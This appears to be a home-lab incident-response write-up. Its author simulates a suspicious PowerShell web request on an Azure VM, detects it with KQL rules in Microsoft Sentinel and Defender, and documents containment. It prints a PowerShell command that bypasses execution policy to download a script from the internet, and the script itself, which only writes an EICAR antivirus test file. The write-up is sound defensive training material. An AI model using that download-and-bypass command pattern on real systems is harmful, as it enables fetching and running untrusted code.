
# 🚨 Incident Response: Powershell Suspicious Web Request

![image](https://github.com/JDanielRod/Incident-Response-Scenario1/blob/main/BruteForcepic.png)

---

## Scenario
Sometimes, malicious actors gain access to systems and attempt to download payloads or tools directly from the internet. This is often done using legitimate tools like PowerShell to blend in with normal activity. By using commands like Invoke-WebRequest, attackers can:

📥 Download files or scripts from external servers
🚀 Execute them immediately, bypassing traditional defenses
📡 Establish communication with Command-and-Control (C2) servers

---

## 🛠️ **Platforms and Tools**
- **Microsoft Sentinel**
- **Microsoft Defender for Endpoint**
- **Kusto Query Language (KQL)**
- **Windows 10 Virtual Machines (Microsoft Azure)**

---

## 🔍 **Objective: Discover Suspicious Web Request and Create Sentinel Scheduled Query Rule**
Implement a **Sentinel Scheduled Query Rule** using KQL in Log Analytics to detect when a suspicious web request is made from devices.

NOTE: I created a VM in Microsoft Azure and ran a powershell script to simulate this type of attack.
---

### **Step 1: Design Query** 

I designed a Sentinel Scheduled Query Rule within Log Analytics that will discover when PowerShell is detected using Invoke-WebRequest to download content.

**Detection Query:**

```kql
DeviceProcessEvents
| where DeviceName == "danlabscen2"
| where FileName == "powershell.exe"
| where ProcessCommandLine contains "Invoke-WebRequest"
```
<img width="605" height="328" alt="image" src="https://github.com/user-attachments/assets/ae5e236d-7560-4761-8057-177997657668" />

NOTE: I ran the script a few times to make sure it would come up in the logs.
---
### **Step 2: Create Alert Rule**

Next, I created a Schedule Query Rule in Sentinel. I used the detection query from above.

<img width="649" height="509" alt="CreateRule2" src="https://github.com/user-attachments/assets/9ff36c9f-cd75-495b-b715-fbdf2e94e774" />

---

### **Step 3: Incident is created**

After creating the Scheduled Query Rule, an incident was created, which I assigned to myself and set the status to active, as I began to work through it.

<img width="298" height="428" alt="AssignIncident" src="https://github.com/user-attachments/assets/ae139b3e-01bc-48ba-aed2-1dfebeed1fe3" />

---

## 🚨 **Incident Response Phases**
### 1️⃣ Preparation
Based on organization.

---

### 2️⃣ Detection & Analysis
#### Observations:

The Suspicious Web Request incident was triggered on 1 device by 1 user.

Upon investigating incident "danrod-powershell suspicious web request", it was discovered the following powershell command was run on danlabscen2:
 
**"powershell.exe" -ExecutionPolicy Bypass -Command Invoke-WebRequest -Uri https://raw.githubusercontent.com/joshmadakor1/lognpacific-public/refs/heads/main/cyber-range/entropy-gorilla/eicar.ps1 -OutFile C:\programdata\eicar.ps1**

<img width="1120" height="561" alt="Investigation2" src="https://github.com/user-attachments/assets/d5a535e6-fa52-4ef7-b193-61421b65d48a" />

---

The script **eicar.ps1** contained:
```powershell
# Define the log file path
$logFile = "C:\ProgramData\entropygorilla.log"
$scriptName = "eicar.ps1"

# Function to log messages
function Log-Message {
    param (
        [string]$message,
        [string]$level = "INFO"
    )
    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $logEntry = "$timestamp [$level] [$scriptName] $message"
    Add-Content -Path $logFile -Value $logEntry
}

# EICAR Test String
$eicarTestString1 = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$'
$eicarTestString2 = '-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'

# Define the file path where EICAR file will be created
$eicarFilePath = "C:\ProgramData\EICAR.txt"

# Start logging
Log-Message "Starting creation of EICAR test file."

try {
    # Check if the file already exists, and if it does, delete it first
    if (Test-Path -Path $eicarFilePath) {
        Remove-Item -Path $eicarFilePath -Force
        Log-Message "Existing EICAR file found and deleted."
    }

    # Create the EICAR test file
    "$($eicarTestString1)EICAR$($eicarTestString2)" | Out-File -FilePath $eicarFilePath -Force
    Log-Message "EICAR test file created at $eicarFilePath."

} catch {
    $errorMessage = "An error occurred while creating the EICAR file: $_"
    Write-Host $errorMessage
    Log-Message $errorMessage "ERROR"
}

# End logging
Log-Message "EICAR test file creation completed."
```
---
## **Further Investigation**

 i contacted the user and asked about their activity during the time of the incident. User tried to download free software, black screen appeard and user stated "nothing happened".

After investigating with MDE, it was determined script did run.

**Script Exectution Detection Query:**
      
  ```kql
let ScriptName = "eicar.ps1";
DeviceProcessEvents
| where DeviceName == "danlabscen2"
| where FileName == "powershell.exe"
| where ProcessCommandLine contains "-File" and ProcessCommandLine has_any (ScriptName)
| order by TimeGenerated
| project TimeGenerated, AccountName, DeviceName, FileName, ProcessCommandLine
| summarize Count = count() by AccountName, DeviceName, FileName, ProcessCommandLine
  ```
<img width="835" height="253" alt="image" src="https://github.com/user-attachments/assets/c1a6681b-8761-4a31-b35d-29c6e7fe0edd" />

Passed scripts to malware engineering team and determined:

eicar.ps1: Logs its activity while safely generating an EICAR antivirus test file in C:\ProgramData to validate security detection.

---

### 3️⃣ Containment, Eradication & Recovery
#### Immediate Actions:
1. **Device Isolation:**
   - Isolated affected device using **Microsoft Defender for Endpoint**.

2. **Anti-Malware Scans:**
   - Performed scans on affected device for potential compromise.

3. **Recovery**
   - After machine came up clean, removed from isolation.


---

### 5️⃣ Post-Incident Activity
1. **Documentation and Lessons Learned:**
   - Place findings in incident activity log
   - Script executed: eicar.ps1
   - Account involved: dano12g9

3. **System Improvements:**
   - Have user go through cyber security awareness training.
   - Begin implentation of policy that restricts use of powershell for non-essential users.

---

## Incident Closure
 
A script was ran after a user tried to download free software and an investigation was conducted for the incident. This incident was classified as a **true positive"". 

<img width="305" height="343" alt="Scen2Closing" src="https://github.com/user-attachments/assets/c61e2543-a872-4013-9020-c99cfe262223" />

